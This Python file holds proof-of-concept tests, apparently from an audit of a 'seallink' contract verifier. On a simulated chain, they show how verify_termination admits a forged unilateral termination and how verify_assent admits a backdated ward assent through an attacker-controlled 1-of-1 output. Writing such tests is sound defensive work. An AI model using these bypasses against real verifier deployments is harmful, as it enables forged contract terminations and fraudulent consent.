#!/usr/bin/env python3
"""
PoC 05: Contract Termination Unbound Spend / Branch Confusion / Missing Party
Status Check (verify_termination) + Historical Ward Assent Backdating via
Attacker-Controlled 1-of-1 `assent_output` (verify_assent).

Confirms concrete vulnerabilities in tools/seallink_verifier.py:
  5A (HIGH): verify_termination (lines 8293-8374) has four compounding flaws:
     (i)  When spend_txid is provided, it ONLY checks 0x08 OP_RETURN and NEVER
          verifies that stx actually spends contract.seal or satisfies Witness
          Profile W — any unrelated tx carrying 0x08 ADMITS!
     (ii) NEVER checks termination_branch against contract.seal.script_policy
          (violating SPEC-05 §2.3 SL-CONT-005): on a both_of_2 contract, a
          single party signs termination_branch="either_party" or "both_together"
          or "issuer_only" and gets ADMIT!
     (iii) For autonomous parties with name_pin, NEVER resolves name_pin on chain,
          NEVER checks 0x0b CredentialBreak (CRED_ISSUER_CLOSED), NAME_ROLE_CHANGED,
          or SUBJECT_ENDED!
     (iv) NEVER checks contract_obj["network"]/["genesis"] against pinned chain
          (and verify_assent line 5703 also omits this check on contract_obj).
  5B (HIGH): verify_assent historical ward anti-backdating check (lines 5753-5767)
     accepts ANY contract.assent_output spent in contract_anchor_txid WITHOUT:
       - Checking assent_output.script_policy is an N-of-N P2WSH multisig
         requiring ward/guardian participation (SPEC-05 §2.2 line 52),
       - Checking contract_anchor_txid carries OP_RETURN 0x07 committing contract_id,
       - Checking Witness Profile W on contract_anchor_txid.
     An adversarial counterparty embeds a 1-of-1 P2WPKH assent_output they
     solely control, spends it at old height H_old (while ward was a minor),
     and YEARS later after emancipation / guardian resignation, colluding
     former guardians backdate a forged ward seallink-assent/1 and get ADMIT!
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv


def _h32(label: str) -> str:
    return sl.sha256(f"poc05:{label}".encode("utf-8")).hex()


def _kp(label: str) -> dict:
    sk = sl.deterministic_privkey(f"poc05:{label}")
    return {"sk": sk, "xonly": sl.xonly_pubkey(sk), "comp": sl.compressed_pubkey(sk)}


def _spk_hex(pol: dict) -> str:
    return sl.compile_script_policy(pol)[0].hex()


def test_5a_verify_termination_unbound_spend_branch_mismatch_and_0x0b_bypass() -> None:
    fx = rm._base_invocation_fixture()
    chain = fx["chain"]
    v = sv.Tier1Verifier()

    p1_own = _kp("t-p1-own")
    p1_gr = _kp("t-p1-gr")
    p2_own = _kp("t-p2-own")
    p2_gr = _kp("t-p2-gr")
    p1_pol = {"kind": "key", "pk": p1_own["comp"]}
    p2_pol = {"kind": "key", "pk": p2_own["comp"]}
    p1_reg = {"txid": _h32("t-p1-reg"), "vout": 0}
    p2_reg = {"txid": _h32("t-p2-reg"), "vout": 0}

    # Put p1 on chain with a CONFIRMED 0x0b CredentialBreak compromising p1_gr at h_c = 749010!
    chain["names"]["id/party-one"] = sv.make_name_history(
        "id/party-one", p1_reg, p1_pol, {"link": {"grant": p1_gr["xonly"]}}, first_height=748000, update_height=749000
    )
    nrec1 = chain["names"]["id/party-one"]
    prev_u = nrec1["updates"][-1]
    brk_doc = {
        "compromised_policy": {"m": 1, "pks": [p1_gr["xonly"]]},
        "genesis": rm.GENESIS_MAIN,
        "h_c": 749010,
        "issuer": {"name": "id/party-one", "registration": p1_reg},
        "name_input": {"txid": prev_u["txid"], "vout": prev_u["vout"]},
        "role": "grant",
        "type": "seallink-credential-break/1",
    }
    prev_val_str = sl.parse_name_output(bytes.fromhex(prev_u["output_script_hex"]))["value"]
    nrec1["updates"].append({
        "confirmed_height": 749020,
        "op": "NAME_UPDATE",
        "opreturn_hex": sl.encode_opreturn(0x0b, sl.signing_digest(brk_doc).hex(), h_c=749010).hex(),
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", sl.compile_script_policy(p1_pol)[0], name=b"id/party-one", value=prev_val_str.encode("utf-8")).hex(),
        "owner_policy": copy.deepcopy(p1_pol),
        "prev_input": {"sighash_bytes": [0x01], "txid": prev_u["txid"], "vout": prev_u["vout"], "witness_policy": copy.deepcopy(prev_u["owner_policy"])},
        "txid": _h32("p1-0x0b-tx"),
        "vout": 0,
    })
    # Confirm p1_gr IS compromised on chain:
    r1, _ = v.resolve_name("id/party-one", sv.ChainView(chain))
    assert v._is_policy_compromised_at(r1, {"name": "id/party-one", "registration": p1_reg}, "grant", {"m": 1, "pks": [p1_gr["xonly"]]}, chain["tip_height"], sv.ChainView(chain))

    # Contract has a strict both_of_2 seal (UNSPENT on chain!) requiring BOTH parties together!
    cseal_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(p1_own["comp"], p2_own["comp"])}
    cseal_tx = _h32("cseal-both2")
    chain["txs"][cseal_tx] = {"confirmed_height": 749000, "outputs": {"0": {"script_pubkey_hex": _spk_hex(cseal_pol)}}}
    contract = {
        "clause_commitments": [sl.clause_commit(_h32("c-s"), {"text": "Mutual contract"})],
        "contract_salt": _h32("c-salt"),
        "genesis": rm.GENESIS_MAIN,
        "network": "main",
        "parties": [
            {"name_pin": {"name": "id/party-one", "owner_policy": p1_pol, "registration": p1_reg}, "party_id": "p1", "role": "party_a", "signing_policy": {"m": 1, "pks": [p1_gr["xonly"]]}},
            {"name_pin": {"name": "id/party-two", "owner_policy": p2_pol, "registration": p2_reg}, "party_id": "p2", "role": "party_b", "signing_policy": {"m": 1, "pks": [p2_gr["xonly"]]}},
        ],
        "profile": "org.seallink/test-term-v1",
        "seal": {"script_policy": cseal_pol, "txid": cseal_tx, "vout": 0},
        "type": "seallink-contract/1",
        "window": {"not_after_height": 790000, "not_before_height": 750000},
    }
    cid = sl.object_id(contract)

    # Attacker using COMPROMISED p1_gr key alone signs termination_branch="either_party"
    # (contradicting both_of_2 script_policy!), pointing spend_txid at a totally UNRELATED
    # transaction (does NOT spend contract.seal, has NO SegWit Witness W!) carrying 0x08!
    term_p = {
        "contract_id": cid,
        "genesis": rm.GENESIS_MAIN,
        "network": "main",
        "reason": "unilateral-forged",
        "issued_at": chain["now"],
        "termination_branch": "either_party",  # MISMATCHES both_of_2!
        "type": "seallink-termination/1",
    }
    term_env = sl.sign_envelope(term_p, [p1_gr["sk"]])
    fake_spend_txid = _h32("unrelated-0x08-tx")
    chain["txs"][fake_spend_txid] = {
        "confirmed_height": 750050,
        "inputs": [{"prev_txid": _h32("random-utxo"), "prev_vout": 7, "script_sig_hex": "00", "witness": []}],  # Does NOT spend cseal_tx:0!
        "opreturn_hex": sl.encode_opreturn(0x08, sl.signing_digest(term_p).hex()).hex(),
        "outputs": {},
    }

    res = v.verify_termination(term_env, contract, sv.ChainView(chain), spend_txid=fake_spend_txid)
    assert res.verdict == "ADMIT", f"Expected verify_termination exploit ADMIT, got {res}"
    print("[CONFIRMED 5A HIGH] verify_termination ADMITTED forged termination despite:")
    print("  1) spend_txid NEVER spends contract.seal (seal remains UNSPENT on chain) and lacks Witness W")
    print("  2) termination_branch='either_party' contradicts contract.seal.script_policy='both_of_2'")
    print("  3) Signer key p1_gr has confirmed 0x0b CredentialBreak (CRED_ISSUER_CLOSED) on id/party-one!")


def test_5b_historical_ward_assent_backdating_via_attacker_1of1_assent_output() -> None:
    of = rm._base_origin_fixture()
    chain = of["chain"]
    ob = of["origin_bundle"]
    origin_p = ob["origin"]["payload"]
    origin_id = sl.object_id(origin_p)
    v = sv.Tier1Verifier(trusted_origin_issuer_pins=of["trusted_origin_issuer_pins"])

    # Activate guardian slot 2 at H=749020 so we have 2 active guardians (contract_assent quorum = 2)
    # at H_old = 749050, then later the ward EMANCIPATES / guardians resign!
    gp_o = origin_p["guardian_policy"]
    reg_cred = of["_keys"]["reg_cred"]
    g1_gr = of["_keys"]["g1_gr"]
    g2_own = _kp("g2-backdate-own")
    g2_gr = of["_keys"]["g2_gr"]
    g2_seal = _kp("g2-backdate-seal")
    g2_pin = {"name": "id/parent-b", "owner_policy": {"kind": "key", "pk": rm._kp("o-g2-own")["comp"]}, "registration": {"txid": rm._h32("g2-reg"), "vout": 0}}
    ob["initial_guardian_disclosures"]["2"] = {"name_pin": g2_pin, "salt_hex": rm._h32("salt-g2")}
    chain["names"]["id/parent-b"] = sv.make_name_history(
        "id/parent-b", g2_pin["registration"], g2_pin["owner_policy"], {"link": {"grant": g2_gr["xonly"]}}, first_height=748000, update_height=748600
    )
    act_pol_2 = {"kind": "branch", "template": "either_of_2", "keys": sl.canonical_branch_pair(gp_o["disposer_pk"], g2_seal["comp"])}
    g2_rec_p = {
        "active_policy": act_pol_2,
        "active_vout": 0,
        "activation_mode": "initial",
        "genesis": rm.GENESIS_MAIN,
        "guardian": g2_pin,
        "issuer": origin_p["issuer"],
        "network": "main",
        "origin_id": origin_id,
        "prev_outpoint": gp_o["slots"][1]["vacant_utxo"],
        "revision": 1,
        "slot": 2,
        "term": {"ceiling_height": 1750000, "mode": "calendar", "not_after_unix": of["_maj_unix"]},
        "type": "seallink-guardian/1",
    }
    g2_rec = sl.sign_envelope(g2_rec_p, [reg_cred["sk"]])
    g2_assent = sl.sign_envelope(
        {
            "expires_at": 1795400000,
            "genesis": rm.GENESIS_MAIN,
            "issued_at": 1795220000,
            "network": "main",
            "nonce": _h32("g2-init-assent"),
            "party_id": "slot-2",
            "party_name": "id/parent-b",
            "party_role": "guardian",
            "target_id": sl.object_id(g2_rec_p),
            "target_type": "seallink-guardian/1",
            "type": "seallink-assent/1",
        },
        [g2_gr["sk"]],
    )
    g2_init_tx = _h32("g2-init-0x12")
    chain["txs"][gp_o["slots"][1]["vacant_utxo"]["txid"]]["outputs"]["0"]["spent_by_txid"] = g2_init_tx
    chain["txs"][g2_init_tx] = {
        "confirmed_height": 749020,
        "inputs": [sv.make_segwit_input(gp_o["slots"][1]["vacant_utxo"]["txid"], 0)],
        "opreturn_hex": sl.encode_opreturn(0x12, sl.content_addr(g2_rec)).hex(),
        "outputs": {"0": {"script_pubkey_hex": _spk_hex(act_pol_2)}},
    }
    ob["guardian_records"].append(g2_rec)
    ob["guardian_assents"].append(g2_assent)

    # Hostile counterparty creates a 1-of-1 P2WPKH assent_output controlled SOLELY by the attacker,
    # spends it at H_old = 749050 in an ordinary transaction (NO 0x07 OP_RETURN, NO ward/guardian
    # signature, NO N-of-N P2WSH!).
    attacker_solo = _kp("attacker-solo-1of1")
    solo_pol = {"kind": "key", "pk": attacker_solo["comp"]}
    ao_create_tx = _h32("attacker-ao-create")
    fake_anchor_tx = _h32("attacker-solo-spend-749050")
    chain["txs"][ao_create_tx] = {
        "confirmed_height": 749040,
        "outputs": {"0": {"script_pubkey_hex": _spk_hex(solo_pol), "spent_by_txid": fake_anchor_tx}},
    }
    chain["txs"][fake_anchor_tx] = {
        "confirmed_height": 749050,
        "block_time": 1795220000,
        "inputs": [sv.make_segwit_input(ao_create_tx, 0)],
        # Notice: NO 0x07 OP_RETURN committing contract_id at all!
        "outputs": {"0": {"script_pubkey_hex": _spk_hex(solo_pol)}},
    }

    # YEARS LATER (after majority / emancipation at H=750100, now=2000005000 > maj_unix=2000000000),
    # the ward is emancipated and guardians have NO authority!
    # The hostile counterparty drafts a brand-new debt contract pointing assent_output at the old
    # 1-of-1 output already spent at H_old=749050, and colluding former guardians backdate a forged
    # ward seallink-assent/1 with issued_at <= t_old < expires_at!
    contract = copy.deepcopy(of["contract"])
    contract["assent_output"] = {"script_policy": solo_pol, "txid": ao_create_tx, "vout": 0}
    cid = sl.object_id(contract)

    # Simulate post-majority tip:
    chain["now"] = 2000005000
    chain["credible_utc_interval"] = [2000004990, 2000005010]
    chain["tip_median_time_past"] = 2000004900
    chain["tip_header_time"] = 2000004990
    chain["tip_first_sight"] = 2000004995
    chain["clock_watermark"] = 2000000000

    backdated_assent_p = {
        "expires_at": 1795300000,
        "genesis": rm.GENESIS_MAIN,
        "guardian_context": {
            "event_class": "contract_assent",
            "origin_id": origin_id,
            "revision": 1,
            "ward_name": "id/child-leo",
        },
        "issued_at": 1795219000,
        "network": "main",
        "nonce": _h32("backdated-ward-assent"),
        "party_id": "student-1",
        "party_name": "id/child-leo",
        "party_role": "student_ward",
        "target_id": cid,
        "target_type": "seallink-contract/1",
        "type": "seallink-assent/1",
    }
    backdated_assent = sl.sign_guardian_envelope(
        backdated_assent_p,
        [
            {"guardian_name": "id/parent-a", "revision": 1, "signers": [g1_gr["sk"]], "slot": 1},
            {"guardian_name": "id/parent-b", "revision": 1, "signers": [g2_gr["sk"]], "slot": 2},
        ],
    )

    res = v.verify_assent(
        backdated_assent,
        contract,
        ob,
        sv.ChainView(chain),
        anchor_time=1795220000,
        anchor_height=749050,
        contract_anchor_txid=fake_anchor_tx,
    )
    assert res.verdict == "ADMIT", f"Expected backdated ward assent ADMIT, got {res}"
    print("[CONFIRMED 5B HIGH] Post-emancipation backdated ward seallink-assent/1 ADMITTED via attacker's 1-of-1 assent_output:")
    print("  1) assent_output.script_policy is 1-of-1 P2WPKH controlled solely by attacker (not N-of-N P2WSH)")
    print("  2) contract_anchor_txid carries NO 0x07 commitment to contract_id")
    print("  3) Former guardians backdated ward assent to H=749050 after ward already reached majority!")


if __name__ == "__main__":
    test_5a_verify_termination_unbound_spend_branch_mismatch_and_0x0b_bypass()
    test_5b_historical_ward_assent_backdating_via_attacker_1of1_assent_output()
    print("\nALL PoC 05 EXPLOITS CONFIRMED.")
